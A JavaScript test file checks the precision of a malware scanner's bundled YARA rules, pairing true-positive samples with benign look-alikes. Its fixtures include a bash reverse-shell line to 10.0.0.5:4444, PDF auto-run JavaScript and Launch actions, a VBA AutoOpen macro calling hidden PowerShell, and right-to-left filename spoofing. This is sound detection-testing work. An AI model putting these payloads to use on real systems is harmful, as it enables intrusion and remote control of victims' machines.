'use strict';
// yara-rules-precision.test.js — bundled rules that used to fire on benign
// files: each case pins one true positive and the benign shape that must
// stay quiet.

const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { loadModules } = require('../helpers/load-bundle.js');

const { YaraEngine } = loadModules(['src/constants.js', 'src/yara-engine.js'], { expose: ['YaraEngine'] });
const RULES_DIR = path.join(__dirname, '..', '..', 'src', 'rules');
const source = fs.readdirSync(RULES_DIR).sort().map(f => fs.readFileSync(path.join(RULES_DIR, f), 'utf8')).join('\n');
const parsed = YaraEngine.parseRules(source);
const rules = parsed.rules || parsed;

function fired(bytes, formatTag) {
  const buf = typeof bytes === 'string' ? Uint8Array.from(Buffer.from(bytes, 'latin1')) : bytes;
  return new Set(Array.from(YaraEngine.scan(buf, rules, { context: { formatTag } }), r => r.ruleName));
}
const utf8 = s => Uint8Array.from(Buffer.from(s, 'utf8'));
const utf16 = s => Uint8Array.from(Buffer.from(s, 'utf16le'));

test('Right_To_Left_Override: RLO before an executable extension', () => {
  assert.ok(fired(utf8('attachment: invoice\u202Efdp.exe\n'), 'plaintext').has('Right_To_Left_Override'));
  assert.ok(fired(utf16('invoice\u202Egnp.scr'), 'lnk').has('Right_To_Left_Override'));
});

test('Right_To_Left_Override: stray U+202E bytes are not spoofing', () => {
  // Binary data contains E2 80 AE by chance; RTL text uses it legitimately.
  assert.ok(!fired(Uint8Array.of(0x89, 0x50, 0x4E, 0x47, 0xE2, 0x80, 0xAE, 0x00, 0x13), 'image').has('Right_To_Left_Override'));
  assert.ok(!fired(utf8('\u202Eשלום world\u202C and a readme.txt'), 'plaintext').has('Right_To_Left_Override'));
});

test('PDF_AutoOpen_Action: needs an active action, not just an initial view', () => {
  const view = '%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction [3 0 R /Fit] >> endobj\n';
  assert.ok(!fired(view, 'pdf').has('PDF_AutoOpen_Action'));
  const js = '%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 5 0 R >> endobj\n5 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj\n';
  assert.ok(fired(js, 'pdf').has('PDF_AutoOpen_Action'));
  const launch = '%PDF-1.4\n1 0 obj << /AA << /O 6 0 R >> >> endobj\n6 0 obj << /S /Launch /F (cmd.exe) >> endobj\n';
  assert.ok(fired(launch, 'pdf').has('PDF_AutoOpen_Action'));
});

// Minimal ELF: magic, e_type at offset 16 (1 = relocatable / .ko, 2 = exec,
// 3 = shared), then whatever strings the case needs.
function elf(type, ...strings) {
  const head = new Uint8Array(64);
  head.set([0x7F, 0x45, 0x4C, 0x46, 2, 1, 1]);
  head[16] = type;
  return Uint8Array.from([...head, ...Buffer.from('\0' + strings.join('\0') + '\0', 'latin1')]);
}

test('Embedded_PE_Header: needs a real PE header, not just MZ', () => {
  const img = new Uint8Array(1024);
  img.set([0x89, 0x50, 0x4E, 0x47]);
  img.set([0x4D, 0x5A], 200);                       // stray MZ
  assert.ok(!fired(img, 'image').has('Embedded_PE_Header'));
  img.set([0x4D, 0x5A], 400); img[400 + 0x3C] = 0x80; img.set([0x50, 0x45, 0, 0], 400 + 0x80);
  assert.ok(fired(img, 'image').has('Embedded_PE_Header'));
  assert.ok(!fired(img, 'zip').has('Embedded_PE_Header'), 'archives hold executables legitimately');
  assert.ok(!fired(img, 'elf').has('Embedded_PE_Header'), 'EFI stubs inside ELF tools');
});

test('ELF_Reverse_Shell: a target, not a bare /dev/tcp feature', () => {
  assert.ok(fired(elf(2, 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'), 'elf').has('ELF_Reverse_Shell'));
  assert.ok(fired(elf(2, 'socket', 'connect', 'dup2', 'execve', '/bin/sh'), 'elf').has('ELF_Reverse_Shell'));
  // bash itself: implements /dev/tcp, links the same calls, and is big.
  const bashLike = Uint8Array.from([...elf(2, '/dev/tcp/', 'socket', 'connect', 'dup2', 'execve', '/bin/sh'), ...new Uint8Array(300 * 1024)]);
  assert.ok(!fired(bashLike, 'elf').has('ELF_Reverse_Shell'));
});

test('ELF_Kernel_Module_Rootkit: only kernel modules touching the syscall table', () => {
  assert.ok(fired(elf(1, '__this_module', 'sys_call_table'), 'elf').has('ELF_Kernel_Module_Rootkit'));
  assert.ok(fired(elf(1, '__this_module', 'kallsyms_lookup_name', 'list_del'), 'elf').has('ELF_Kernel_Module_Rootkit'));
  // kmod / perf: executables that load modules and read kallsyms.
  assert.ok(!fired(elf(3, 'init_module', 'finit_module', 'kallsyms_lookup_name', '__this_module'), 'elf').has('ELF_Kernel_Module_Rootkit'));
});

test('ELF_Container_Escape and ELF_BPF_Rootkit: primitives, not runtime vocabulary', () => {
  assert.ok(fired(elf(2, 'release_agent', 'notify_on_release'), 'elf').has('ELF_Container_Escape'));
  assert.ok(!fired(elf(2, 'docker', 'kubernetes', 'mount', 'chroot', '/proc/sysrq-trigger', 'CAP_SYS_ADMIN'), 'elf').has('ELF_Container_Escape'));
  assert.ok(fired(elf(2, 'bpf_probe_write_user'), 'elf').has('ELF_BPF_Rootkit'));
  assert.ok(!fired(elf(2, 'bpf_probe_read', 'tracepoint', 'kprobe', 'BPF_PROG_LOAD'), 'elf').has('ELF_BPF_Rootkit'));
});

test('PPAM_PPTM_AddIn and Office_Equation_Editor_CLSID', () => {
  const zip = name => Uint8Array.from(Buffer.from('PK\x03\x04' + '\0'.repeat(26) + name, 'latin1'));
  assert.ok(fired(zip('ppt/vbaProject.bin'), 'pptx').has('PPAM_PPTM_AddIn'));
  assert.ok(!fired(zip('word/vbaProject.bin'), 'docx').has('PPAM_PPTM_AddIn'));
  const ole = Uint8Array.from([0xD0, 0xCF, 0x11, 0xE0, ...Buffer.from('Equation.3')]);
  const hits = YaraEngine.scan(ole, rules, { context: { formatTag: 'doc' } }).filter(r => r.ruleName === 'Office_Equation_Editor_CLSID');
  assert.equal(hits.length, 1);
  assert.equal(hits[0].meta.severity, 'medium');
});

test('VBA shell rules: Shell with a variable argument', () => {
  const vba = src => Uint8Array.from(Buffer.from('PK\x03\x04\r\nAttribute VB_Name = "M"\r\n' + src, 'latin1'));
  const hit = fired(vba('Sub AutoOpen()\r\n  cmd = "powershell.exe -nop -w hidden"\r\n  Shell cmd, vbHide\r\nEnd Sub\r\n'), 'docx');
  assert.ok(hit.has('VBA_Shell_Execution'));
  assert.ok(hit.has('VBA_PowerShell_Invocation'));
  // Prose in a comment is not a call.
  assert.ok(!fired(vba("' Shell execution detection demo\r\nSub A()\r\nEnd Sub\r\n"), 'docx').has('VBA_Shell_Execution'));
});
